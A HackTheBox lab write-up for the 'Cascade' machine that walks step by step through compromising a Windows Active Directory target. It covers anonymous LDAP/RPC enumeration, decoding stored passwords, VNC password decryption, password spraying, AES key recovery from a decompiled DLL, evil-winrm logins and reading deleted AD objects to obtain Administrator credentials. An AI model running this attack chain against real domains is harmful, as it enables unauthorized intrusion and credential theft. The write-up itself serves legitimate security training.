---
title: "Cascade HackTheBox Writeup: Active Directory Enumeration and Credential Recovery"
description: >-
  Cascade HackTheBox Medium writeup covering anonymous LDAP enumeration, VNC
  credential recovery, WinRM access, and Active Directory Recycle Bin
  investigation.
icon: microsoft
---

# Cascade HackTheBox Writeup: Active Directory Enumeration and Credential Recovery

{% embed url="https://app.hackthebox.com/machines/Cascade" %}

{% hint style="warning" %}
**Skills**

* Anonymous RPC and LDAP enumeration in Active Directory.
* SMB share analysis and VNC password recovery.
* WinRM access and SQLite database investigation.
* Active Directory Recycle Bin artifact analysis.
{% endhint %}

Cascade is a Windows Active Directory target. The compromise path starts with anonymous domain enumeration. It then chains exposed credentials through SMB, WinRM, and audit records.

### Reconnaissance

#### Prepare the workspace

{% code overflow="wrap" %}
```bash
ping -c 1 10.129.8.2

mkdir -p {nmap,content,scripts,exploit}
export target=10.129.8.2
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (1789).png" alt=""><figcaption></figcaption></figure>

#### Scan for open ports

{% code overflow="wrap" %}
```bash
nmap -p- --open -sS -n -Pn -vvv --min-rate 5000 10.129.8.2 -oG allPorts
```
{% endcode %}

The scan identifies `53`, `88`, `135`, `139`, `389`, `445`, `636`, `3268`, `3269`, `5985`, `49154`, `49155`, `49157`, `49158`, and `49165`.

<figure><img src="../../.gitbook/assets/image (1790).png" alt=""><figcaption></figcaption></figure>

Run targeted service and version detection:

{% code overflow="wrap" %}
```bash
nmap -sCV -p53,88,135,139,389,445,636,3268,3269,5985,49154,49155,49157,49158,49165 10.129.8.2 -oN targeted
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (1791).png" alt=""><figcaption></figcaption></figure>

The services identify the `cascade.local` domain. Add the domain to the local hosts file:

{% code overflow="wrap" %}
```bash
echo '10.129.8.2 cascade.local' | sudo tee -a /etc/hosts
```
{% endcode %}

#### Enumerate the domain anonymously

Anonymous RPC access permits domain user enumeration:

{% code overflow="wrap" %}
```bash
rpcclient -U '' -N "10.129.8.2"

enumdomusers
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (1793).png" alt=""><figcaption></figcaption></figure>

The enumeration returns the following users:

{% code overflow="wrap" %}
```bash
CascGuest
arksvc
s.smith
r.thompson
util
j.wakefield
s.hickson
j.goodhand
a.turnbull
e.crowe
b.hanson
d.burman
BackupSvc
j.allen
i.croft
```
{% endcode %}

Enumerate groups as well:

{% code overflow="wrap" %}
```bash
enumdomgroups
```
{% endcode %}

{% code overflow="wrap" %}
```bash
group:[Enterprise Read-only Domain Controllers] rid:[0x1f2]
group:[Domain Users] rid:[0x201]
group:[Domain Guests] rid:[0x202]
group:[Domain Computers] rid:[0x203]
group:[Group Policy Creator Owners] rid:[0x208]
group:[DnsUpdateProxy] rid:[0x44f]
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (1794).png" alt=""><figcaption></figcaption></figure>

Query the domain controller name:

{% code overflow="wrap" %}
```bash
dsr_getdcname cascade.local
```
{% endcode %}

The domain controller is `CASC-DC1.cascade.local`. Add it to the hosts file:

```bash
echo '10.129.8.2 CASC-DC1.cascade.local' | sudo tee -a /etc/hosts
```

<figure><img src="../../.gitbook/assets/image (1792).png" alt=""><figcaption></figcaption></figure>

Anonymous LDAP access exposes additional directory attributes. Save the output for review:

{% code overflow="wrap" %}
```bash
ldapsearch -x -H ldap://cascade.local -b "dc=cascade,dc=local" > ldapinfo.txt
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (1795).png" alt=""><figcaption></figcaption></figure>

Search the output for user attributes and non-standard fields:

<figure><img src="../../.gitbook/assets/image (1796).png" alt=""><figcaption></figcaption></figure>

The `r.thompson` object contains an additional attribute:

{% code overflow="wrap" %}
```bash
cascadeLegacyPwd: clk0bjVldmE=
```
{% endcode %}

The Base64 value decodes to a password:

{% code overflow="wrap" %}
```bash
echo 'clk0bjVldmE=' | base64 -d; echo

rY4n5eva
```
{% endcode %}

This produces valid credentials for `r.thompson`:

{% code overflow="wrap" %}
```bash
r.thompson
rY4n5eva
```
{% endcode %}

Confirm the credentials against SMB:

{% code overflow="wrap" %}
```bash
nxc smb 10.129.8.2 -u 'r.thompson' -p 'rY4n5eva'
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (1797).png" alt=""><figcaption></figcaption></figure>

`r.thompson` cannot access WinRM. Enumerate accessible SMB shares instead.

#### Inspect the Data share

{% code overflow="wrap" %}
```bash
smbmap -H 10.129.8.2 -u 'r.thompson' -p 'rY4n5eva'
```
{% endcode %}

The account can access these shares:

* Data
* NETLOGON
* print$
* SYSVOL

<figure><img src="../../.gitbook/assets/image (1799).png" alt=""><figcaption></figcaption></figure>

Connect to the `Data` share:

{% code overflow="wrap" %}
```bash
smbclient //10.129.8.2/Data/ -U 'r.thompson%rY4n5eva'
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (1800).png" alt=""><figcaption></figcaption></figure>

The `IT` directory contains the following files:

{% code overflow="wrap" %}
```bash
.
├── Email
│   └── Meeting_Notes_June_2018.html
├── Logs
│   ├── ArkAdRecycleBin.log
│   └── dcdiag.log
└── Temp
    └── VNC Install.reg
```
{% endcode %}

The meeting notes contain an important account reference:

> From: Steve Smith
>
> To: IT (Internal)
>
> Sent: 14 June 2018 14:07
>
> Subject: Meeting Notes
>
> For anyone that missed yesterday’s meeting (I’m looking at you Ben). Main points are below:
>
> \-- New production network will be going live on Wednesday so keep an eye out for any issues.
>
> \-- We will be using a temporary account to perform all tasks related to the network migration and this account will be deleted at the end of 2018 once the migration is complete. This will allow us to identify actions related to the migration in security logs etc. Username is TempAdmin (password is the same as the normal admin account password).
>
> \-- The winner of the “Best GPO” competition will be announced on Friday so get your submissions in soon.
>
> Steve

`TempAdmin` was created for the migration and shares the standard administrator password.

<figure><img src="../../.gitbook/assets/image (1803).png" alt=""><figcaption></figcaption></figure>

The `VNC Install.reg` file contains an encrypted VNC password:

{% code overflow="wrap" %}
```
"Password"=hex:6b,cf,2a,4b,6e,5a,ca,0f
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (1811).png" alt=""><figcaption></figcaption></figure>

VNC stores this value with its known fixed-key encryption. Decrypt the hexadecimal value with a VNC password decoder:

{% embed url="https://keydecryptor.com/decryption-tools/vnc" %}

The decrypted password is:

* sT333ve2

<figure><img src="../../.gitbook/assets/image (1818).png" alt=""><figcaption></figcaption></figure>

Test the password against the enumerated users:

{% code overflow="wrap" %}
```bash
nxc smb 10.129.8.2 -u users -p 'sT333ve2' --continue-on-success
```
{% endcode %}

The password belongs to `s.smith`.

<figure><img src="../../.gitbook/assets/image (1826).png" alt=""><figcaption></figcaption></figure>

`s.smith` belongs to **Remote Management Users**, so it can access WinRM:

{% code overflow="wrap" %}
```bash
nxc winrm 10.129.8.2 -u 's.smith' -p 'sT333ve2'

evil-winrm -i 10.129.8.2 -u 's.smith' -p 'sT333ve2' 
```
{% endcode %}

#### Capture the user flag

<figure><img src="../../.gitbook/assets/image (1827).png" alt=""><figcaption></figcaption></figure>

### Privilege escalation

#### Access the Audit share

The `s.smith` account can read the `Audit$` SMB share:

{% code overflow="wrap" %}
```bash
smbmap -H 10.129.8.2 -u 's.smith' -p 'sT333ve2' 
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (1829).png" alt=""><figcaption></figcaption></figure>

Connect to the share:

{% code overflow="wrap" %}
```bash
smbclient //10.129.8.2/Audit$ -U 's.smith%sT333ve2'
```
{% endcode %}

The share contains the audit application and its supporting files.

<figure><img src="../../.gitbook/assets/image (1832).png" alt=""><figcaption></figcaption></figure>

#### Review the audit database

The `DB` directory contains `Audit.db`. Open it with SQLite:

{% code overflow="wrap" %}
```bash
sqlite3 Audit.db
```
{% endcode %}

List the available tables:

{% code overflow="wrap" %}
```bash
.tables
```
{% endcode %}

The database contains `DeletedUserAudit`, `Ldap`, and `Misc`.

{% code overflow="wrap" %}
```bash
DeletedUserAudit  
Ldap              
Misc
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (1833).png" alt=""><figcaption></figcaption></figure>

Review the schema to understand the stored data:

{% code overflow="wrap" %}
```bash
.schema

CREATE TABLE IF NOT EXISTS "Ldap" (
	"Id"	INTEGER PRIMARY KEY AUTOINCREMENT,
	"uname"	TEXT,
	"pwd"	TEXT,
	"domain"	TEXT
);
CREATE TABLE sqlite_sequence(name,seq);
CREATE TABLE IF NOT EXISTS "Misc" (
	"Id"	INTEGER PRIMARY KEY AUTOINCREMENT,
	"Ext1"	TEXT,
	"Ext2"	TEXT
);
CREATE TABLE IF NOT EXISTS "DeletedUserAudit" (
	"Id"	INTEGER PRIMARY KEY AUTOINCREMENT,
	"Username"	TEXT,
	"Name"	TEXT,
	"DistinguishedName"	TEXT
);
```
{% endcode %}

Query the deleted-user audit records:

```sql
SELECT * FROM DeletedUserAudit;
```

The table records several deleted objects, including `TempAdmin`:

{% code overflow="wrap" %}
```bash
6|test|Test
DEL:ab073fb7-6d91-4fd1-b877-817b9e1b0e6d|CN=Test\0ADEL:ab073fb7-6d91-4fd1-b877-817b9e1b0e6d,CN=Deleted Objects,DC=cascade,DC=local
7|deleted|deleted guy
DEL:8cfe6d14-caba-4ec0-9d3e-28468d12deef|CN=deleted guy\0ADEL:8cfe6d14-caba-4ec0-9d3e-28468d12deef,CN=Deleted Objects,DC=cascade,DC=local
9|TempAdmin|TempAdmin
DEL:5ea231a1-5bb4-4917-b07a-75a57f4c188a|CN=TempAdmin\0ADEL:5ea231a1-5bb4-4917-b07a-75a57f4c188a,CN=Deleted Objects,DC=cascade,DC=local
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (1834).png" alt=""><figcaption></figcaption></figure>

Query the LDAP credential records:

```sql
SELECT * FROM Ldap;
```

The `Ldap` table contains an encrypted password for `ArkSvc`:

{% code overflow="wrap" %}
```
1|ArkSvc|BQO5l5Kj9MdErXx6Q6AGOw==|cascade.local
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (1835).png" alt=""><figcaption></figcaption></figure>

#### Recover the ArkSvc password

The audit application uses `CascCrypto.dll` to decrypt LDAP credentials. Decompile the DLL with ILSpy to inspect the decryption routine:

{% embed url="https://github.com/icsharpcode/ilspy" %}

{% code overflow="wrap" %}
```bash
ilspy /workspace/exploit/Audit/CascCrypto.dll
```
{% endcode %}

The `Decrypt` function exposes the AES initialization vector:

```
1tdyjCbY1Ix49842
```

<figure><img src="../../.gitbook/assets/image (1).png" alt=""><figcaption></figcaption></figure>

The application binary contains the AES key. Extract Unicode strings from `CascAudit.exe`:

{% code overflow="wrap" %}
```bash
strings CascAudit.exe -e l 
```
{% endcode %}

```
c4scadek3y654321
```

<figure><img src="../../.gitbook/assets/image (1836).png" alt=""><figcaption></figcaption></figure>

Decrypt the `ArkSvc` ciphertext from the `Ldap` table with these values:

| Input                 | Value                      |
| --------------------- | -------------------------- |
| AES ciphertext        | `BQO5l5Kj9MdErXx6Q6AGOw==` |
| Initialization vector | `1tdyjCbY1Ix49842`         |
| AES key               | `c4scadek3y654321`         |

Use an AES decryption tool with those inputs:

{% embed url="https://www.devglan.com/online-tools/aes-encryption-decryption" %}

<figure><img src="../../.gitbook/assets/image (1837).png" alt=""><figcaption></figcaption></figure>

The decrypted password is `w3lc0meFr31nd`. Confirm it for `ArkSvc`:

{% code overflow="wrap" %}
```bash
nxc smb 10.129.8.2 -u 'ArkSvc' -p 'w3lc0meFr31nd'
```
{% endcode %}

Connect through WinRM:

{% code overflow="wrap" %}
```bash
evil-winrm -i 10.129.8.2 -u 'ArkSvc' -p 'w3lc0meFr31nd'
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (1838).png" alt=""><figcaption></figcaption></figure>

#### Recover the Administrator password

BloodHound shows that `ArkSvc` belongs to **IT** and **AD Recycle Bin**. The latter group can read deleted Active Directory objects.

<figure><img src="../../.gitbook/assets/image (1839).png" alt=""><figcaption></figcaption></figure>

List deleted objects and their properties:

{% code overflow="wrap" %}
```powershell
Get-ADObject -filter 'isDeleted -eq $true' -includeDeletedObjects -Properties *
```
{% endcode %}

The deleted `TempAdmin` object exposes a Base64-encoded password:

```
YmFDVDNyMWFOMDBkbGVz
```

<figure><img src="../../.gitbook/assets/image (1840).png" alt=""><figcaption></figcaption></figure>

Decode the value:

{% code overflow="wrap" %}
```bash
echo 'YmFDVDNyMWFOMDBkbGVz' | base64 -d
```
{% endcode %}

```
baCT3r1aN00dles
```

The earlier meeting notes state that `TempAdmin` shares the Administrator password. Confirm the credential:

{% code overflow="wrap" %}
```bash
nxc smb 10.129.8.2 -u 'Administrator' -p 'baCT3r1aN00dles'
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (1841).png" alt=""><figcaption></figcaption></figure>

Connect as `Administrator` and retrieve `root.txt`:

{% code overflow="wrap" %}
```bash
evil-winrm -i 10.129.8.2 -u 'Administrator' -p 'baCT3r1aN00dles'
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (1842).png" alt=""><figcaption></figcaption></figure>
